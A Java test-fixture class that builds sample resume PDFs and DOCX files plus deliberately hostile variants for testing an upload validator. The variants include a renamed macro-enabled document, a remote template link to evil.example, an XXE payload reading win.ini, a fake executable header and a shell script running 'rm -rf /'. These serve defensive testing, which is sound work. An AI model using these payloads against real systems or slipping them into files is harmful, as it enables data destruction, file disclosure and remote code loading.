package com.codemaster.resume;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.UncheckedIOException;
import java.nio.charset.StandardCharsets;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.function.Consumer;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;
import java.util.zip.ZipOutputStream;
import org.apache.pdfbox.cos.COSDictionary;
import org.apache.pdfbox.cos.COSName;
import org.apache.pdfbox.pdmodel.PDDocument;
import org.apache.pdfbox.pdmodel.PDPage;
import org.apache.pdfbox.pdmodel.PDPageContentStream;
import org.apache.pdfbox.pdmodel.font.PDType1Font;
import org.apache.pdfbox.pdmodel.font.Standard14Fonts;
import org.apache.poi.xwpf.usermodel.XWPFDocument;

/** Builds real resume files, and deliberately hostile variants of them, in memory. */
final class ResumeFixtures {

    static final List<String> RESUME_LINES = List.of(
            "Asha Verma",
            "Senior Backend Engineer, 9 years of experience",
            "Summary",
            "Backend engineer who builds payment systems.",
            "Technical Skills",
            "Languages: Java, Kotlin, SQL",
            "Frameworks: Spring Boot, Hibernate, JPA, Kafka",
            "Cloud: AWS, S3, SQS, Docker, Kubernetes",
            "Experience",
            "Lead Engineer, Northwind Payments",
            "2019 - Present",
            "- Built microservices on Spring Boot that process 2M payments a day",
            "- Moved the settlement pipeline to Kafka and cut latency by 60%",
            "Software Engineer, Contoso Retail",
            "2015 - 2019",
            "- Designed REST APIs with JWT and OAuth2 for the order system",
            "Projects",
            "Ledger Reconciliation Service",
            "- Event-driven reconciliation using Kafka and SQS with idempotent consumers",
            "Inventory Cache",
            "- Redis backed cache with cache-aside and TTL invalidation",
            "Education",
            "B.Tech Computer Science, National Institute of Technology, 2014");

    private ResumeFixtures() {
    }

    static byte[] validPdf() {
        return pdf(RESUME_LINES, doc -> {
        });
    }

    /** A PDF whose catalog gets one extra entry, so any forbidden name can be planted. */
    static byte[] pdfWithCatalogEntry(String key, COSDictionary value) {
        return pdf(RESUME_LINES, doc -> doc.getDocumentCatalog().getCOSObject().setItem(COSName.getPDFName(key), value));
    }

    static COSDictionary dictWithAction(String actionType) {
        COSDictionary dictionary = new COSDictionary();
        dictionary.setItem(COSName.S, COSName.getPDFName(actionType));
        return dictionary;
    }

    static byte[] pdf(List<String> lines, Consumer<PDDocument> customise) {
        try (PDDocument document = new PDDocument()) {
            PDPage page = new PDPage();
            document.addPage(page);
            try (PDPageContentStream content = new PDPageContentStream(document, page)) {
                content.beginText();
                content.setFont(new PDType1Font(Standard14Fonts.FontName.HELVETICA), 10);
                content.setLeading(13);
                content.newLineAtOffset(40, 760);
                for (String line : lines) {
                    content.showText(line);
                    content.newLine();
                }
                content.endText();
            }
            customise.accept(document);
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            document.save(out);
            return out.toByteArray();
        } catch (IOException e) {
            throw new UncheckedIOException(e);
        }
    }

    static byte[] validDocx() {
        return docx(RESUME_LINES);
    }

    static byte[] docx(List<String> lines) {
        try (XWPFDocument document = new XWPFDocument()) {
            for (String line : lines) {
                document.createParagraph().createRun().setText(line);
            }
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            document.write(out);
            return out.toByteArray();
        } catch (IOException e) {
            throw new UncheckedIOException(e);
        }
    }

    /** Rewrites a DOCX: {@code replace} maps an entry name to new bytes (null removes it), {@code add} adds entries. */
    static byte[] rezip(byte[] docx, Map<String, byte[]> replace, Map<String, byte[]> add) {
        try (ZipInputStream in = new ZipInputStream(new ByteArrayInputStream(docx));
             ByteArrayOutputStream bytes = new ByteArrayOutputStream();
             ZipOutputStream out = new ZipOutputStream(bytes)) {
            ZipEntry entry;
            while ((entry = in.getNextEntry()) != null) {
                byte[] content = in.readAllBytes();
                if (replace.containsKey(entry.getName())) {
                    content = replace.get(entry.getName());
                    if (content == null) {
                        continue;
                    }
                }
                out.putNextEntry(new ZipEntry(entry.getName()));
                out.write(content);
                out.closeEntry();
            }
            for (Map.Entry<String, byte[]> extra : add.entrySet()) {
                out.putNextEntry(new ZipEntry(extra.getKey()));
                out.write(extra.getValue());
                out.closeEntry();
            }
            out.finish();
            return bytes.toByteArray();
        } catch (IOException e) {
            throw new UncheckedIOException(e);
        }
    }

    static byte[] entry(byte[] docx, String name) {
        try (ZipInputStream in = new ZipInputStream(new ByteArrayInputStream(docx))) {
            ZipEntry entry;
            while ((entry = in.getNextEntry()) != null) {
                if (entry.getName().equals(name)) {
                    return in.readAllBytes();
                }
            }
        } catch (IOException e) {
            throw new UncheckedIOException(e);
        }
        throw new IllegalArgumentException("No entry " + name);
    }

    static byte[] docxWithEntry(String name, byte[] content) {
        return rezip(validDocx(), Map.of(), Map.of(name, content));
    }

    /** What a macro-enabled .docm looks like, renamed to .docx: a VBA project part and a macro content type. */
    static byte[] docmRenamedToDocx() {
        byte[] base = validDocx();
        String types = new String(entry(base, "[Content_Types].xml"), StandardCharsets.UTF_8)
                .replace("wordprocessingml.document.main+xml", "ms-word.document.macroEnabled.main+xml");
        Map<String, byte[]> replace = new LinkedHashMap<>();
        replace.put("[Content_Types].xml", types.getBytes(StandardCharsets.UTF_8));
        return rezip(base, replace, Map.of("word/vbaProject.bin", new byte[] {(byte) 0xD0, (byte) 0xCF, 0x11, (byte) 0xE0}));
    }

    static byte[] docxWithExternalRelationship() {
        byte[] base = validDocx();
        String rels = new String(entry(base, "word/_rels/document.xml.rels"), StandardCharsets.UTF_8)
                .replace("</Relationships>",
                        "<Relationship Id=\"rId99\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" "
                                + "Target=\"http://evil.example/template.dotm\" TargetMode=\"External\"/></Relationships>");
        return rezip(base, Map.of("word/_rels/document.xml.rels", rels.getBytes(StandardCharsets.UTF_8)), Map.of());
    }

    static byte[] docxWithXxe() {
        String xml = "<?xml version=\"1.0\"?><!DOCTYPE d [<!ENTITY xxe SYSTEM \"file:///c:/windows/win.ini\">]>"
                + "<w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\">"
                + "<w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body></w:document>";
        return rezip(validDocx(), Map.of("word/document.xml", xml.getBytes(StandardCharsets.UTF_8)), Map.of());
    }

    /** The bytes of a Windows executable header, as an attacker would rename it to resume.pdf. */
    static byte[] fakeExecutable() {
        byte[] bytes = new byte[2048];
        bytes[0] = 'M';
        bytes[1] = 'Z';
        return bytes;
    }

    static byte[] shellScript() {
        return "#!/bin/sh\nrm -rf /\n".getBytes(StandardCharsets.UTF_8);
    }
}
